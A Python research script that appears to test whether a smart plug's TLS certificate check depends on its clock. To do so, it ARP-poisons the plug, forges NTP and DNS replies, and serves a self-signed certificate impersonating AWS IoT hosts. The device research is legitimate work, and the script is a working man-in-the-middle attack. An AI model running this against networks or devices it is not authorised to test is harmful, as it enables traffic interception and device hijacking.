"""Phase 1d-bis: does the plug's TLS cert validation depend on its clock?

Hypothesis (user's idea): if we move the plug's time (via NTP spoofing) to a
point where the normal validity check behaves differently -- e.g. an unset/boot
clock, or a time past the real AWS cert's expiry -- the plug might relax
validation or fall back, letting a local broker in.

Design that isolates the TIME gate from the CA-SIGNATURE gate:
  - Our fake broker cert is given an ENORMOUS validity window (1999..2099), so
    the clock can NEVER be the reason the plug rejects it.
  - We spoof NTP to a chosen time (--epoch).
  - We point the AWS IoT hostname at our fake TLS broker.
Then:
  - If the plug COMPLETES the TLS handshake (reaches ClientKeyExchange / MQTT),
    validation is effectively off for this clock -> local broker is viable.
  - If the plug still sends FIN right after our Certificate, the block is the
    CA-signature pin, which NTP cannot affect -> NTP route is dead.

Run elevated; power-cycle the plug when prompted so it re-syncs NTP and reconnects.
    .venv\\Scripts\\python research\\wifi\\ntp_cert_test.py --minutes 5 --epoch 0
--epoch values:  0 = 1970 boot/unset;  far-future = e.g. 2208988800 (year 2040);
                 or leave default (a recent-but-plausible time).
ARP is restored on exit; power-cycle the plug again afterwards to restore cloud.
"""

from __future__ import annotations

import argparse
import datetime as dt
import pathlib
import socket
import ssl
import struct
import threading
import time

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID
from scapy.all import (  # type: ignore[import-untyped]
    ARP,
    DNS,
    DNSQR,
    DNSRR,
    IP,
    UDP,
    Ether,
    conf,
    get_if_hwaddr,
    getmacbyip,
    sendp,
    sniff,
)

PLUG_IP = "192.168.0.202"
PLUG_MAC = "d0:c9:07:a2:93:c0"
GATEWAY_IP = "192.168.0.1"
AWS_HOST = "aqm3wd1qlc3dy-ats.iot.us-east-1.amazonaws.com."
NTP_UNIX_DELTA = 2208988800  # seconds between 1900 (NTP) and 1970 (Unix) epochs

_lock = threading.Lock()
_log_f = None


def log(msg: str) -> None:
    line = f"{dt.datetime.now().isoformat(timespec='milliseconds')}  {msg}"
    print(line, flush=True)
    with _lock:
        if _log_f:
            _log_f.write(line + "\n")
            _log_f.flush()


def make_cert(out_dir: pathlib.Path) -> tuple[str, str]:
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "*.iot.us-east-1.amazonaws.com")])
    cert = (
        x509.CertificateBuilder()
        .subject_name(name).issuer_name(name)
        .public_key(key.public_key()).serial_number(x509.random_serial_number())
        .not_valid_before(dt.datetime(1999, 1, 1, tzinfo=dt.timezone.utc))
        .not_valid_after(dt.datetime(2099, 1, 1, tzinfo=dt.timezone.utc))
        .add_extension(x509.SubjectAlternativeName(
            [x509.DNSName("*.iot.us-east-1.amazonaws.com"), x509.DNSName("*.amazonaws.com")]), False)
        .sign(key, hashes.SHA256())
    )
    cp, kp = out_dir / "fake-wide.crt", out_dir / "fake-wide.key"
    cp.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
    kp.write_bytes(key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8,
                                     serialization.NoEncryption()))
    return str(cp), str(kp)


def ntp_reply(recv_pkt, spoof_unix: float) -> bytes:
    """Build a 48-byte NTP server response echoing the client's transmit ts as origin."""
    client = recv_pkt[UDP].payload.load if recv_pkt[UDP].payload else b"\x00" * 48
    client = (client + b"\x00" * 48)[:48]
    xmit_from_client = client[40:48]  # client's transmit timestamp -> our origin
    t = spoof_unix + NTP_UNIX_DELTA
    secs = int(t)
    frac = int((t - secs) * (1 << 32))
    ts = struct.pack("!II", secs, frac)
    li_vn_mode = 0x24  # LI=0, VN=4, Mode=4 (server)
    pkt = struct.pack("!B B B b II", li_vn_mode, 1, client[2] or 4, -6, 0, 0)  # stratum1, poll, precision
    pkt += struct.pack("!II", 0, 0)  # root delay, root dispersion
    pkt += b"GOVE"  # reference id
    pkt += ts  # reference timestamp
    pkt += xmit_from_client  # origin timestamp (echo client's transmit)
    pkt += ts  # receive timestamp
    pkt += ts  # transmit timestamp
    return pkt


def main() -> None:
    global _log_f
    ap = argparse.ArgumentParser()
    ap.add_argument("--minutes", type=float, default=5)
    ap.add_argument("--epoch", type=float, default=None,
                    help="spoofed Unix time to feed the plug (0=1970 boot; big=future). Default: real time.")
    ap.add_argument("--dns-ip", default="192.168.0.110")
    ap.add_argument("--out", default="research/data/captures")
    args = ap.parse_args()
    spoof_unix = args.epoch if args.epoch is not None else time.time()

    conf.verb = 0
    iface, my_ip, _ = conf.route.route(PLUG_IP)
    if "loopback" in str(iface).lower():
        raise SystemExit("Npcap stopped: run  sc.exe start npcap  (elevated)")
    my_mac = get_if_hwaddr(iface)
    spoof_ips = [GATEWAY_IP] + ([args.dns_ip] if args.dns_ip else [])
    real_macs = {ip: getmacbyip(ip) for ip in spoof_ips}
    for ip, mac in real_macs.items():
        if not mac or mac == "ff:ff:ff:ff:ff:ff":
            raise SystemExit(f"cannot resolve MAC for {ip}")

    out_dir = pathlib.Path(args.out)
    out_dir.mkdir(parents=True, exist_ok=True)
    stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
    _log_f = (out_dir / f"ntp-cert-{stamp}.log").open("w", encoding="utf-8")
    log(f"iface={iface} me={my_mac}/{my_ip}  spoof NTP time -> {dt.datetime.utcfromtimestamp(spoof_unix)} UTC "
        f"(unix {spoof_unix:.0f})  cert validity 1999..2099")
    cp, kp = make_cert(out_dir)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.set_ciphers("ALL:@SECLEVEL=0")
    ctx.load_cert_chain(cp, kp)

    stop = threading.Event()

    def poison() -> None:
        pkts = [Ether(dst=PLUG_MAC) / ARP(op=2, pdst=PLUG_IP, hwdst=PLUG_MAC, psrc=ip, hwsrc=my_mac) for ip in spoof_ips]
        while not stop.is_set():
            sendp(pkts, iface=iface)
            stop.wait(1)

    def restore() -> None:
        pkts = [Ether(dst=PLUG_MAC) / ARP(op=2, pdst=PLUG_IP, hwdst=PLUG_MAC, psrc=ip, hwsrc=mac)
                for ip, mac in real_macs.items()]
        for _ in range(5):
            sendp(pkts, iface=iface)
            time.sleep(0.5)

    def on_pkt(pkt) -> None:  # noqa: ANN001
        if Ether not in pkt or pkt[Ether].src.lower() != PLUG_MAC:
            return
        # NTP interception (any destination) -> forged time
        if pkt.haslayer(UDP) and pkt[UDP].dport == 123:
            reply = ntp_reply(pkt, spoof_unix)
            resp = (Ether(src=my_mac, dst=PLUG_MAC) / IP(src=pkt[IP].dst, dst=PLUG_IP)
                    / UDP(sport=123, dport=pkt[UDP].sport) / reply)
            sendp(resp, iface=iface)
            log(f"NTP query to {pkt[IP].dst} -> spoofed time sent")
            return
        # DNS
        if pkt.haslayer(DNS) and pkt.haslayer(UDP) and pkt[UDP].dport == 53 and pkt[DNS].qr == 0 and pkt.haslayer(DNSQR):
            qname = pkt[DNSQR].qname.decode(errors="replace")
            qtype = pkt[DNSQR].qtype
            if qtype == 1 and qname.lower() == AWS_HOST:
                answer, note = my_ip, "SPOOFED->broker"
            else:
                try:
                    answer = socket.gethostbyname(qname.rstrip(".")) if qtype == 1 else None
                except OSError:
                    answer = None
                note = "real"
            log(f"DNS {qname} type={qtype} -> {answer} ({note})")
            resp = (Ether(src=my_mac, dst=PLUG_MAC) / IP(src=pkt[IP].dst, dst=PLUG_IP)
                    / UDP(sport=53, dport=pkt[UDP].sport)
                    / DNS(id=pkt[DNS].id, qr=1, aa=0, rd=1, ra=1, qd=pkt[DNS].qd,
                          an=DNSRR(rrname=qname, type="A", ttl=30, rdata=answer) if answer else None,
                          rcode=0 if (answer or qtype != 1) else 3))
            sendp(resp, iface=iface)

    def handle(client: socket.socket, addr) -> None:  # noqa: ANN001
        log(f"TCP connect from {addr} -> TLS handshake (clock should be {spoof_unix:.0f})")
        client.settimeout(15)
        try:
            tls = ctx.wrap_socket(client, server_side=True)
        except ssl.SSLError as e:
            log(f"RESULT: handshake FAILED: {e.reason or e} -> CA-pin rejection (time-independent). NTP route DEAD.")
            client.close()
            return
        except OSError as e:
            log(f"handshake aborted by peer: {e!r} -> plug closed after seeing our cert (CA-pin). NTP route DEAD.")
            client.close()
            return
        log(f"RESULT: handshake SUCCEEDED ({tls.version()}) under spoofed clock -> VALIDATION RELAXED! "
            f"local broker viable at this time setting.")
        try:
            data = tls.recv(512)
            log(f"  first app bytes from plug: {data[:64]!r}")
            tls.sendall(b"\x20\x02\x00\x00")  # MQTT CONNACK, in case it is MQTT
        except OSError:
            pass
        tls.close()

    def broker() -> None:
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("0.0.0.0", 8883))
        srv.listen(5)
        srv.settimeout(1)
        while not stop.is_set():
            try:
                c, a = srv.accept()
            except TimeoutError:
                continue
            threading.Thread(target=handle, args=(c, a), daemon=True).start()
        srv.close()

    bpf = f"ether src {PLUG_MAC} and (udp port 53 or udp port 123)"
    threads = [
        threading.Thread(target=broker, daemon=True),
        threading.Thread(target=lambda: sniff(iface=iface, filter=bpf, prn=on_pkt, store=False,
                                              stop_filter=lambda _: stop.is_set()), daemon=True),
    ]
    try:
        for t in threads:
            t.start()
        time.sleep(1)
        threading.Thread(target=poison, daemon=True).start()
        log(">>> NOW: unplug the plug, wait 5 s, plug it back in (forces NTP re-sync + reconnect). Watching...")
        end = time.monotonic() + args.minutes * 60
        while time.monotonic() < end:
            time.sleep(0.5)
    except KeyboardInterrupt:
        log("interrupted")
    finally:
        stop.set()
        restore()
        log(">>> Done. ARP restored. Power-cycle the plug again so it re-syncs real time and reconnects to cloud.")
        if _log_f:
            _log_f.close()


if __name__ == "__main__":
    main()
